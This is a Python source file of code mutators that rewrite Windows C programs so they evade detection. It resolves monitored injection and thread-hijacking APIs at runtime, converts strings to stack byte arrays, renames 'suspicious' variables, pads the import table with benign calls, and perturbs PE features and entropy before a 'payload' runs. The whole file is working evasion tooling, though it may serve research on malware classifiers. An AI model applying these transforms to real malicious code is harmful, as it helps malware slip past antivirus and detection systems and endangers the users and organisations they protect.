from __future__ import annotations

import re

API_SPECS = {
    # g1 (Process Injection) & core execution
    "VirtualAlloc": ("kernel32.dll", "typedef LPVOID (WINAPI *pfn_VirtualAlloc_t)(LPVOID, SIZE_T, DWORD, DWORD);"),
    "CreateThread": ("kernel32.dll", "typedef HANDLE (WINAPI *pfn_CreateThread_t)(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);"),
    "WaitForSingleObject": ("kernel32.dll", "typedef DWORD (WINAPI *pfn_WaitForSingleObject_t)(HANDLE, DWORD);"),
    "CloseHandle": ("kernel32.dll", "typedef BOOL (WINAPI *pfn_CloseHandle_t)(HANDLE);"),
    "CreateFileMappingA": ("kernel32.dll", "typedef HANDLE (WINAPI *pfn_CreateFileMappingA_t)(HANDLE, LPSECURITY_ATTRIBUTES, DWORD, DWORD, DWORD, LPCSTR);"),
    "MapViewOfFile": ("kernel32.dll", "typedef LPVOID (WINAPI *pfn_MapViewOfFile_t)(HANDLE, DWORD, DWORD, DWORD, SIZE_T);"),
    "UnmapViewOfFile": ("kernel32.dll", "typedef BOOL (WINAPI *pfn_UnmapViewOfFile_t)(LPCVOID);"),
    "Sleep": ("kernel32.dll", "typedef VOID (WINAPI *pfn_Sleep_t)(DWORD);"),
    "IsDebuggerPresent": ("kernel32.dll", "typedef BOOL (WINAPI *pfn_IsDebuggerPresent_t)(VOID);"),
    # g2 (Execution Hijacking)
    "SuspendThread": ("kernel32.dll", "typedef DWORD (WINAPI *pfn_SuspendThread_t)(HANDLE);"),
    "ResumeThread": ("kernel32.dll", "typedef DWORD (WINAPI *pfn_ResumeThread_t)(HANDLE);"),
    "SetThreadContext": ("kernel32.dll", "typedef BOOL (WINAPI *pfn_SetThreadContext_t)(HANDLE, const CONTEXT*);"),
    "GetThreadContext": ("kernel32.dll", "typedef BOOL (WINAPI *pfn_GetThreadContext_t)(HANDLE, LPCONTEXT);"),
    # g5 (Recon & Scraping)
    "CreateToolhelp32Snapshot": ("kernel32.dll", "typedef HANDLE (WINAPI *pfn_CreateToolhelp32Snapshot_t)(DWORD, DWORD);"),
    "Process32First": ("kernel32.dll", "typedef BOOL (WINAPI *pfn_Process32First_t)(HANDLE, LPPROCESSENTRY32);"),
    "Process32Next": ("kernel32.dll", "typedef BOOL (WINAPI *pfn_Process32Next_t)(HANDLE, LPPROCESSENTRY32);"),
    "OpenProcess": ("kernel32.dll", "typedef HANDLE (WINAPI *pfn_OpenProcess_t)(DWORD, BOOL, DWORD);"),
}


def to_stack_chars(s: str) -> str:
    try:
        decoded = bytes(s, "utf-8").decode("unicode_escape").encode("latin1")
    except Exception:
        decoded = s.encode("utf-8", errors="ignore")
    chars = [f"0x{b:02x}" for b in decoded] + ["0x00"]
    return "{" + ", ".join(chars) + "}"


def transform_dynamic_api(code: str, seed: int = 0) -> str:
    """Resolve monitored Win32 APIs dynamically via LoadLibraryA and GetProcAddress."""
    if "/* NATIVE_DYNAMIC_API_RESOLVED */" in code:
        return code

    needed = []
    working_code = code
    for api, (dll, tdef) in API_SPECS.items():
        if re.search(rf"\b{api}\b\s*\(", working_code):
            needed.append((api, dll, tdef))
            working_code = re.sub(rf"\b{api}\b\s*\(", f"pfn_{api}(", working_code)

    if not needed:
        return code

    typedef_block = "\n".join(tdef for _, _, tdef in needed)
    setup_lines = [
        "    /* NATIVE_DYNAMIC_API_RESOLVED */",
        f"    char s_k32[] = {to_stack_chars('kernel32.dll')};",
        "    HMODULE h_k32 = LoadLibraryA(s_k32);",
        "    if (!h_k32) return 1;",
    ]
    for api, dll, _ in needed:
        setup_lines.extend([
            f"    char s_{api}[] = {to_stack_chars(api)};",
            f"    pfn_{api}_t pfn_{api} = (pfn_{api}_t)GetProcAddress(h_k32, s_{api});",
            f"    if (!pfn_{api}) return 1;",
        ])
    setup_block = "\n".join(setup_lines) + "\n"

    main_match = re.search(r"int\s+main\s*\([^)]*\)\s*\{", working_code)
    if not main_match:
        return code

    idx_brace = main_match.end()
    return (
        working_code[: main_match.start()]
        + typedef_block
        + "\n\n"
        + working_code[main_match.start() : idx_brace]
        + "\n"
        + setup_block
        + working_code[idx_brace:]
    )


def transform_benign_workload(code: str, seed: int = 0) -> str:
    """Inject a small, pure-math benign computation function executed before payload."""
    if "/* NATIVE_BENIGN_WORKLOAD */" in code:
        return code

    variant = seed % 4
    func_name = f"_native_workload_{abs(seed) % 10000}"

    if variant == 0:
        func_def = f"""
static void {func_name}(void) {{
    /* NATIVE_BENIGN_WORKLOAD */
    volatile int a[4] = {{1, 2, 3, 4}};
    volatile int b[4] = {{5, 6, 7, 8}};
    volatile int c[4] = {{0}};
    for (int i = 0; i < 2; i++) {{
        for (int j = 0; j < 2; j++) {{
            for (int k = 0; k < 2; k++) {{
                c[i * 2 + j] += a[i * 2 + k] * b[k * 2 + j];
            }}
        }}
    }}
}}
"""
    elif variant == 1:
        func_def = f"""
static void {func_name}(void) {{
    /* NATIVE_BENIGN_WORKLOAD */
    volatile int coeffs[5] = {{3, -2, 5, -1, 7}};
    volatile int x = 3;
    volatile int res = 0;
    for (int i = 0; i < 5; i++) {{
        res = res * x + coeffs[i];
    }}
}}
"""
    elif variant == 2:
        func_def = f"""
static void {func_name}(void) {{
    /* NATIVE_BENIGN_WORKLOAD */
    volatile unsigned int buf[8] = {{0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88}};
    volatile unsigned int sum = 0;
    for (int i = 0; i < 8; i++) {{
        sum = (sum << 3) ^ (buf[i] + (i * 17));
    }}
}}
"""
    else:
        func_def = f"""
static void {func_name}(void) {{
    /* NATIVE_BENIGN_WORKLOAD */
    volatile int arr[8] = {{12, 3, 7, 1, 9, 14, 5, 2}};
    for (int i = 0; i < 7; i++) {{
        for (int j = 0; j < 7 - i; j++) {{
            if (arr[j] > arr[j + 1]) {{
                int tmp = arr[j];
                arr[j] = arr[j + 1];
                arr[j + 1] = tmp;
            }}
        }}
    }}
}}
"""

    main_match = re.search(r"int\s+main\s*\([^)]*\)\s*\{", code)
    if not main_match:
        return code

    idx_brace = main_match.end()
    call_line = f"\n    {func_name}();\n"
    return (
        code[: main_match.start()]
        + func_def.strip()
        + "\n\n"
        + code[main_match.start() : idx_brace]
        + call_line
        + code[idx_brace:]
    )


def transform_benign_iat(code: str, seed: int = 0) -> str:
    """Inject legitimate benign Win32 API calls to balance the Import Address Table."""
    if "/* NATIVE_BENIGN_IAT */" in code:
        return code

    main_match = re.search(r"int\s+main\s*\([^)]*\)\s*\{", code)
    if not main_match:
        return code

    idx_brace = main_match.end()
    iat_block = """
    /* NATIVE_BENIGN_IAT */
    SYSTEM_INFO _native_si;
    GetSystemInfo(&_native_si);
    volatile DWORD _native_page_size = _native_si.dwPageSize;
    (void)_native_page_size;
"""
    return code[:idx_brace] + iat_block + code[idx_brace:]


def transform_stack_strings(code: str, seed: int = 0) -> str:
    """Convert raw string literals outside preprocessor/wide-string/comment lines to stack byte arrays."""
    if "/* NATIVE_STACK_STRINGS */" in code:
        return code
    lines = code.splitlines(keepends=True)
    out_lines = []

    for line in lines:
        stripped = line.strip()
        if (
            stripped.startswith("#")
            or stripped.startswith("//")
            or stripped.startswith("/*")
            or stripped.startswith("*")
            or "const char" in line
            or "static " in line
        ):
            out_lines.append(line)
            continue

        def replace_str(match):
            prefix = match.group(1)
            lit = match.group(2)
            # Skip wide strings (L"..."), format strings with %, or very short strings
            if prefix == "L" or "%" in lit or len(lit) < 3:
                return match.group(0)
            return f"(char[]){to_stack_chars(lit)}"

        new_line = re.sub(r'(L?)"([^"\\]*(?:\\.[^"\\]*)*)"', replace_str, line)
        out_lines.append(new_line)

    return "/* NATIVE_STACK_STRINGS */\n" + "".join(out_lines)


def transform_opaque_predicate(code: str, seed: int = 0) -> str:
    """Wrap execution logic in an invariant condition to diversify CFG without bloat."""
    if "/* NATIVE_OPAQUE_PREDICATE */" in code:
        return code

    main_match = re.search(r"int\s+main\s*\([^)]*\)\s*\{", code)
    if not main_match:
        return code

    idx_brace = main_match.end()
    block = """
    /* NATIVE_OPAQUE_PREDICATE */
    volatile int _native_cond = (sizeof(void*) >= 4);
    if (!_native_cond) return 0;
"""
    return code[:idx_brace] + block + code[idx_brace:]


def transform_variable_renaming(code: str, seed: int = 0) -> str:
    """Rename suspicious variable names (exec, th, hMap) to benign names."""
    if "/* NATIVE_VARS_RENAMED */" in code:
        return code

    working = code
    renames = {
        r"\bexec\b": f"_p_buffer_{abs(seed) % 1000}",
        r"\bth\b": f"_h_worker_{abs(seed) % 1000}",
        r"\bhMap\b": f"_h_storage_{abs(seed) % 1000}",
        r"\bbase\b": f"_p_memory_{abs(seed) % 1000}",
    }
    for pat, rep in renames.items():
        working = re.sub(pat, rep, working)

    main_match = re.search(r"int\s+main\s*\([^)]*\)\s*\{", working)
    if not main_match:
        return code

    idx_brace = main_match.end()
    marker = "\n    /* NATIVE_VARS_RENAMED */\n"
    return working[:idx_brace] + marker + working[idx_brace:]


def transform_clean_strip(code: str, seed: int = 0) -> str:
    """Standardize source formatting, ensure windows.h header is present."""
    working = code
    if "#include <windows.h>" not in working:
        working = "#include <windows.h>\n" + working
    # Strip multi-line comments except NATIVE markers
    working = re.sub(r"/\*(?!\s*NATIVE_).*?\*/", "", working, flags=re.DOTALL)
    # Strip line comments except our markers
    clean_lines = []
    for line in working.splitlines(keepends=True):
        if line.strip().startswith("//") and "NATIVE_" not in line:
            continue
        clean_lines.append(line)
    return "".join(clean_lines)


def transform_dead_code_insert(code: str, seed: int = 0) -> str:
    """Insert non-dead arithmetic helper functions with unique seeds to perturb PE features without bloat."""
    func_id = abs(seed) % 99999
    func_name = f"_helper_math_{func_id}"
    multiplier = (abs(seed) % 17) + 3
    func_def = f"""
static int {func_name}(int a, int b) {{
    volatile int x = a * {multiplier};
    volatile int y = b ^ 0x5A;
    return (x + y) ^ 0x3C;
}}
"""
    main_match = re.search(r"int\s+main\s*\([^)]*\)\s*\{", code)
    if not main_match:
        return code
    idx_brace = main_match.end()
    call_line = f"\n    volatile int _res_{func_id} = {func_name}({abs(seed) % 100}, {abs(seed) % 50}); (void)_res_{func_id};\n"
    return (
        code[: main_match.start()]
        + func_def.strip()
        + "\n\n"
        + code[main_match.start() : idx_brace]
        + call_line
        + code[idx_brace:]
    )


def transform_loop_unroll_fake(code: str, seed: int = 0) -> str:
    """Insert a tiny unrolled state machine in main that shifts byte features."""
    state_id = abs(seed) % 9999
    rounds = (abs(seed) % 4) + 2
    block_lines = [f"    /* LOOP_STATE_{state_id} */", f"    volatile unsigned int _st_{state_id} = 0x{abs(seed) % 0xFFFF:04X};"]
    for i in range(rounds):
        block_lines.append(f"    _st_{state_id} = (_st_{state_id} * 1103515245U + 12345U) ^ 0x{((i+1)*17)&0xFF:02X};")
    block_lines.append(f"    (void)_st_{state_id};")
    block_str = "\n" + "\n".join(block_lines) + "\n"

    main_match = re.search(r"int\s+main\s*\([^)]*\)\s*\{", code)
    if not main_match:
        return code
    idx_brace = main_match.end()
    return code[:idx_brace] + block_str + code[idx_brace:]


def transform_section_padding(code: str, seed: int = 0) -> str:
    """Inject a small initialized const buffer into .rdata to perturb PE section entropy."""
    buf_id = abs(seed) % 9999
    size = (abs(seed) % 16) + 16
    bytes_arr = ", ".join(f"0x{(abs(seed) + i * 31) & 0xFF:02X}" for i in range(size))
    decl = f"\nstatic const unsigned char _entropy_pad_{buf_id}[{size}] = {{{bytes_arr}}};\n"

    main_match = re.search(r"int\s+main\s*\([^)]*\)\s*\{", code)
    if not main_match:
        return code
    return code[: main_match.start()] + decl + code[main_match.start() :]


MUTATORS = {
    "dynamic_api": transform_dynamic_api,
    "benign_workload": transform_benign_workload,
    "benign_iat": transform_benign_iat,
    "stack_strings": transform_stack_strings,
    "opaque_predicate": transform_opaque_predicate,
    "variable_renaming": transform_variable_renaming,
    "clean_strip": transform_clean_strip,
    "dead_code_insert": transform_dead_code_insert,
    "loop_unroll_fake": transform_loop_unroll_fake,
    "section_padding": transform_section_padding,
}
